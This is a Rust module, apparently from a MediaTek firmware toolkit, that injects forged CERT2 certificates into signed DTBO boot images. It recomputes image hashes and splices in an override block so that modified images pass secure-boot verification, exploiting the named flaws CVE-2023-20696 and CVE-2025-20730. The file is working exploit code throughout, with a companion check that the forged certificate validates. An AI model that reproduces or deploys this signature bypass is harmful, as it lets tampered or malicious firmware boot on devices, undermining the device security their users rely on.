// SPDX-License-Identifier: GPL-3.0-or-later
// mtk-dtbo-toolkit - MTK DTBO image toolchain (derived from mtk-logo-toolkit)
//
// This program is free software: you can redistribute it and/or modify
// it under the terms of the GNU General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// This program is distributed in the hope that it will be useful,
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU General Public License for more details.
//
// You should have received a copy of the GNU General Public License
// along with this program.  If not, see <https://www.gnu.org/licenses/>.

//! CERT2 fake-certificate injection for DTBO images with an *appended* MTK SEC
//! certificate chain.
//!
//! Layout handled here (e.g. MT6853 / CANNON stock `dtbo.img`):
//!
//! ```text
//! [dt_table_header 32B][dt_entry table][DTB 0..N][pad to 4B]
//! [part_hdr cert1 512B][cert1 DER][part_hdr cert2 512B][cert2 DER]
//! ```
//!
//! Hash coverage (verified against the stock image):
//! - image header hash (OID 2.16.886.2454.2.4) = SHA-256(`[0 .. header_size]`)
//! - image hash        (OID 2.16.886.2454.2.1) = SHA-256(`[header_size .. chain_start]`)
//!
//! `chain_start` is `total_size` rounded up to 4 bytes (the cert chain begins
//! there; the alignment padding is covered by the image hash).
//!
//! The injection itself is identical to the logo path (CVE-2023-20696 legacy /
//! CVE-2025-20730 modern) and is idempotent.

use crate::asn1_der;
use crate::cert_inject::{self, BypassMode};
use crate::dtbo_format;
use crate::part_header::{self, PartHeader, IMAGE_TYPE_CERT2, PART_MAGIC};

/// Located DTBO + appended cert chain geometry.
pub struct DtboLayout {
    pub total_size: usize,
    pub header_size: usize,
    pub chain_start: usize,
}

/// Locate the appended cert chain: scan 4-byte aligned offsets starting at
/// `total_size` rounded up to 4 (allowing up to 64 bytes of padding).
fn find_chain_start(image: &[u8], total_size: usize) -> Option<usize> {
    let end = (total_size + 64).min(image.len());
    let mut off = (total_size + 3) & !3;
    while off + 4 <= end {
        if u32::from_le_bytes(image[off..off + 4].try_into().unwrap()) == PART_MAGIC {
            return Some(off);
        }
        off += 4;
    }
    None
}

/// Parse the DTBO header and locate the cert chain (if present).
pub fn read_layout(image: &[u8]) -> anyhow::Result<DtboLayout> {
    let (total_size, header_size) = dtbo_format::read_header(image)?;
    let chain_start = find_chain_start(image, total_size)
        .ok_or_else(|| anyhow::anyhow!("no appended cert chain found after total_size 0x{:x}", total_size))?;
    Ok(DtboLayout {
        total_size,
        header_size,
        chain_start,
    })
}

/// Parse the `part_hdr_t` chain starting at `chain_start`.
fn parse_chain(image: &[u8], chain_start: usize) -> anyhow::Result<Vec<part_header::ParsedPart>> {
    let mut parts = Vec::new();
    let mut offset = chain_start;
    while offset + part_header::PART_HEADER_SIZE <= image.len() {
        let header = PartHeader::parse(&image[offset..])
            .map_err(|e| anyhow::anyhow!("bad part header at 0x{:x}: {}", offset, e))?;
        if header.magic != PART_MAGIC {
            anyhow::bail!("bad part_hdr magic at 0x{:x}", offset);
        }
        let data_offset = offset + part_header::PART_HEADER_SIZE;
        if data_offset + header.data_size as usize > image.len() {
            anyhow::bail!("part {:?} data overruns image at 0x{:x}", header.name, offset);
        }
        let data = image[data_offset..data_offset + header.data_size as usize].to_vec();
        let is_end = header.is_list_end != 0;
        let padded = header.padded_data_size();
        parts.push(part_header::ParsedPart {
            header,
            header_offset: offset,
            data_offset,
            data,
        });
        offset = data_offset + padded;
        if is_end {
            break;
        }
    }
    if parts.is_empty() {
        anyhow::bail!("empty cert chain at 0x{:x}", chain_start);
    }
    Ok(parts)
}

fn find_cert2<'a>(
    parts: &'a [part_header::ParsedPart],
) -> anyhow::Result<&'a part_header::ParsedPart> {
    parts
        .iter()
        .find(|p| p.header.image_type == IMAGE_TYPE_CERT2)
        .ok_or_else(|| anyhow::anyhow!("CERT2 partition not found in cert chain"))
}

/// Hash inputs for the DTBO layout: header bytes and content bytes.
fn extract_dtbo_hash_inputs(
    image: &[u8],
    layout: &DtboLayout,
) -> (Vec<u8>, Vec<u8>) {
    (
        image[..layout.header_size].to_vec(),
        image[layout.header_size..layout.chain_start].to_vec(),
    )
}

/// Inject a fake CERT2 into a DTBO image.
///
/// - If the image already carries a cert chain, it is used (any previous
///   injection is stripped first, making this idempotent).
/// - If not, the chain is copied from `template` (the stock signed image).
pub fn inject(
    image: &[u8],
    template: Option<&[u8]>,
    mode: BypassMode,
) -> anyhow::Result<Vec<u8>> {
    let (total_size, header_size) = dtbo_format::read_header(image)
        .map_err(|e| anyhow::anyhow!("input is not a valid DTBO image: {}", e))?;
    crate::vprintln!(
        "  DTBO: total_size=0x{:x}  header_size={}  mode: {:?}",
        total_size, header_size, mode
    );

    let mut img = image.to_vec();
    let mut chain_start = find_chain_start(&img, total_size);

    if chain_start.is_none() {
        let template = template.ok_or_else(|| {
            anyhow::anyhow!(
                "image has no appended cert chain; provide --template <original signed image>"
            )
        })?;
        let (t_total, _) = dtbo_format::read_header(template)
            .map_err(|e| anyhow::anyhow!("template is not a valid DTBO image: {}", e))?;
        let t_chain = find_chain_start(template, t_total)
            .ok_or_else(|| anyhow::anyhow!("template has no appended cert chain"))?;
        let chain = &template[t_chain..];
        // Pad to 16 bytes and fold the padding into total_size so the signed
        // content boundary is unambiguous: chain_start == total_size ==
        // round_up(total_size, 4/8/16). All plausible verifier rules agree.
        let cs = (total_size + 15) & !15;
        img.resize(cs, 0);
        img[4..8].copy_from_slice(&(cs as u32).to_be_bytes());
        img.extend_from_slice(chain);
        chain_start = Some(cs);
        println!(
            "[INFO] cert chain copied from template ({} B @0x{:x})",
            chain.len(),
            cs
        );
    }
    let chain_start = chain_start.unwrap();
    let layout = DtboLayout {
        total_size,
        header_size,
        chain_start,
    };

    let parts = parse_chain(&img, chain_start)?;
    let cert2 = find_cert2(&parts)?;
    crate::vprintln!(
        "  CERT2: hdr_off=0x{:08x}  blob_off=0x{:08x}  dsize={}",
        cert2.header_offset, cert2.data_offset, cert2.header.data_size
    );

    let der_blob = &img[cert2.data_offset..cert2.data_offset + cert2.header.data_size as usize];
    let original = asn1_der::strip_injection(der_blob);
    let original: &[u8] = original.as_ref();
    if original.len() != der_blob.len() {
        println!("[INFO] previous injection stripped; re-signing");
    }

    let (original_cert2_der, original_relative_offset) =
        asn1_der::find_original_cert2_sequence(original)?;
    crate::vprintln!(
        "  Original CERT2 DER at rel=0x{:x}, size={}",
        original_relative_offset, original_cert2_der.len()
    );

    let header_hash_bit =
        asn1_der::find_bit_string_after_oid(original, asn1_der::OID_IMAGE_HEADER_HASH);
    let image_hash_bit = asn1_der::find_bit_string_after_oid(original, asn1_der::OID_IMAGE_HASH);
    let (header_hash_bit, image_hash_bit) = match (header_hash_bit, image_hash_bit) {
        (Some(h), Some(i)) if !h.is_empty() && !i.is_empty() => (h, i),
        _ => anyhow::bail!("Image Header Hash / Image Hash OID not found in CERT2"),
    };
    let old_header_digest = &header_hash_bit[1..];
    let old_image_digest = &image_hash_bit[1..];
    let algorithm = cert_inject::algorithm_from_digest_length(old_header_digest.len())
        .or_else(|| cert_inject::algorithm_from_digest_length(old_image_digest.len()))
        .ok_or_else(|| {
            anyhow::anyhow!(
                "cannot identify hash algorithm (header len={}, image len={})",
                old_header_digest.len(),
                old_image_digest.len()
            )
        })?;

    let (header_bytes, content_bytes) = extract_dtbo_hash_inputs(&img, &layout);
    let new_header_digest = cert_inject::compute_hash_digest(&header_bytes, algorithm);
    let new_image_digest = cert_inject::compute_hash_digest(&content_bytes, algorithm);

    crate::vprintln!("  Algorithm: {}", algorithm);
    crate::vprintln!("  hash ranges: header=[0x0..0x{:x}]  content=[0x{:x}..0x{:x}]",
        layout.header_size, layout.header_size, layout.chain_start);
    crate::vprintln!("  old header hash: {}", hex::encode(old_header_digest));
    crate::vprintln!("  new header hash: {}", hex::encode(&new_header_digest));
    crate::vprintln!("  old image  hash: {}", hex::encode(old_image_digest));
    crate::vprintln!("  new image  hash: {}", hex::encode(&new_image_digest));

    let override_block =
        cert_inject::build_hash_override_block(&new_header_digest, &new_image_digest);
    crate::vprintln!("  Override block 0xA0: {} bytes", override_block.len());

    let new_blob = match mode {
        BypassMode::Legacy => {
            let wrapper_block = asn1_der::build_bit_string_tlv(original_cert2_der);
            crate::vprintln!("  Legacy BIT STRING wrapper: {} bytes", wrapper_block.len());
            let mut blob = Vec::new();
            blob.extend_from_slice(&wrapper_block);
            blob.extend_from_slice(&override_block);
            blob.extend_from_slice(original);
            blob
        }
        BypassMode::Modern => {
            let mut blob = Vec::new();
            blob.extend_from_slice(&override_block);
            blob.extend_from_slice(original);
            blob
        }
    };

    let out = cert_inject::splice_cert2_blob(
        &img,
        cert2.data_offset,
        cert2.header_offset,
        &cert2.header,
        &new_blob,
    );
    let new_padded = part_header::round_up(new_blob.len(), cert2.header.align_size as usize);
    crate::vprintln!(
        "  New CERT2 dsize={}  padded={}  align={}",
        new_blob.len(),
        new_padded,
        cert2.header.align_size
    );
    Ok(out)
}

/// Verify an injected fake cert on a DTBO image. Auto-detects legacy/modern.
pub fn verify(image: &[u8], image_name: &str) -> anyhow::Result<()> {
    crate::vprintln!("  Image: {}  Size: {} bytes", image_name, image.len());
    let layout = read_layout(image).map_err(|e| {
        anyhow::anyhow!("[ERROR] {}", e)
    })?;
    crate::vprintln!(
        "  DTBO: total_size=0x{:x}  header_size={}  chain_start=0x{:x}",
        layout.total_size, layout.header_size, layout.chain_start
    );

    let parts = parse_chain(image, layout.chain_start)?;
    let cert2 = find_cert2(&parts)?;
    let der_blob =
        &image[cert2.data_offset..cert2.data_offset + cert2.header.data_size as usize];

    let first_tlv = match asn1_der::parse_first_tlv(der_blob) {
        Some(f) => f,
        None => {
            anyhow::bail!(
                "[FAIL] cannot parse CERT2 blob at hdr_off=0x{:08x} - no valid TLV",
                cert2.header_offset
            );
        }
    };

    let is_legacy_bitstring = first_tlv.0 == 0 && first_tlv.2 == 3;
    let is_top_level_override = first_tlv.0 == 2 && first_tlv.1 && first_tlv.2 == 0;

    let (mode_label, override_content) = if is_legacy_bitstring {
        let after_wrapper = &der_blob[first_tlv.4..];
        let second_tlv = asn1_der::parse_first_tlv(after_wrapper);
        let is_override = matches!(second_tlv, Some(s) if s.0 == 2 && s.1 && s.2 == 0);
        if !is_override {
            anyhow::bail!(
                "[FAIL] legacy BIT STRING present ({} bytes) but no 0xA0 override block after it",
                first_tlv.4
            );
        }
        let s = second_tlv.unwrap();
        crate::vprintln!("  CERT2 hdr_off=0x{:08x}  legacy layout detected", cert2.header_offset);
        crate::vprintln!("  BIT STRING wrapper: {} bytes", first_tlv.4);
        crate::vprintln!("  0xA0 override block: {} bytes", s.4);
        ("legacy", after_wrapper[s.3..s.4].to_vec())
    } else if is_top_level_override {
        crate::vprintln!("  CERT2 hdr_off=0x{:08x}  modern layout detected", cert2.header_offset);
        crate::vprintln!("  0xA0 override block: {} bytes", first_tlv.4);
        ("modern", der_blob[first_tlv.3..first_tlv.4].to_vec())
    } else {
        anyhow::bail!(
            "[FAIL] no fake cert detected at CERT2 (hdr_off=0x{:08x}) - first tag is class={} num={}",
            cert2.header_offset,
            first_tlv.0,
            first_tlv.2
        );
    };

    let injected_header_hash = asn1_der::find_bit_string_after_oid(
        &override_content,
        asn1_der::OID_IMAGE_HEADER_HASH,
    );
    let injected_image_hash =
        asn1_der::find_bit_string_after_oid(&override_content, asn1_der::OID_IMAGE_HASH);
    let (injected_header_hash, injected_image_hash) = match (injected_header_hash, injected_image_hash) {
        (Some(h), Some(i)) if !h.is_empty() && !i.is_empty() => (h, i),
        _ => anyhow::bail!("[FAIL] 0xA0 override block missing header/image hash OID"),
    };
    let injected_header_digest = &injected_header_hash[1..];
    let injected_image_digest = &injected_image_hash[1..];
    let algorithm = cert_inject::algorithm_from_digest_length(injected_header_digest.len())
        .ok_or_else(|| {
            anyhow::anyhow!(
                "[FAIL] cannot identify injected hash algorithm (length {})",
                injected_header_digest.len()
            )
        })?;

    let (header_bytes, content_bytes) = extract_dtbo_hash_inputs(image, &layout);
    let current_header_digest = cert_inject::compute_hash_digest(&header_bytes, algorithm);
    let current_image_digest = cert_inject::compute_hash_digest(&content_bytes, algorithm);

    crate::vprintln!("  Algorithm: {}", algorithm);
    crate::vprintln!("  hash ranges: header=[0x0..0x{:x}]  content=[0x{:x}..0x{:x}]",
        layout.header_size, layout.header_size, layout.chain_start);
    crate::vprintln!("  injected header hash: {}", hex::encode(injected_header_digest));
    crate::vprintln!("  current  header hash: {}", hex::encode(&current_header_digest));
    crate::vprintln!("  injected image  hash: {}", hex::encode(injected_image_digest));
    crate::vprintln!("  current  image  hash: {}", hex::encode(&current_image_digest));

    let header_match = injected_header_digest == current_header_digest.as_slice();
    let image_match = injected_image_digest == current_image_digest.as_slice();
    if header_match && image_match {
        println!(
            "[OK] fake cert valid ({}, {}) — header & image hashes match",
            mode_label, algorithm
        );
        Ok(())
    } else {
        let (h, i) = (
            if header_match { "ok" } else { "MISMATCH" },
            if image_match { "ok" } else { "MISMATCH" },
        );
        anyhow::bail!(
            "[FAIL] fake cert present ({}, {}) but hashes differ: header={} image={} — content changed, re-sign",
            mode_label, algorithm, h, i
        );
    }
}
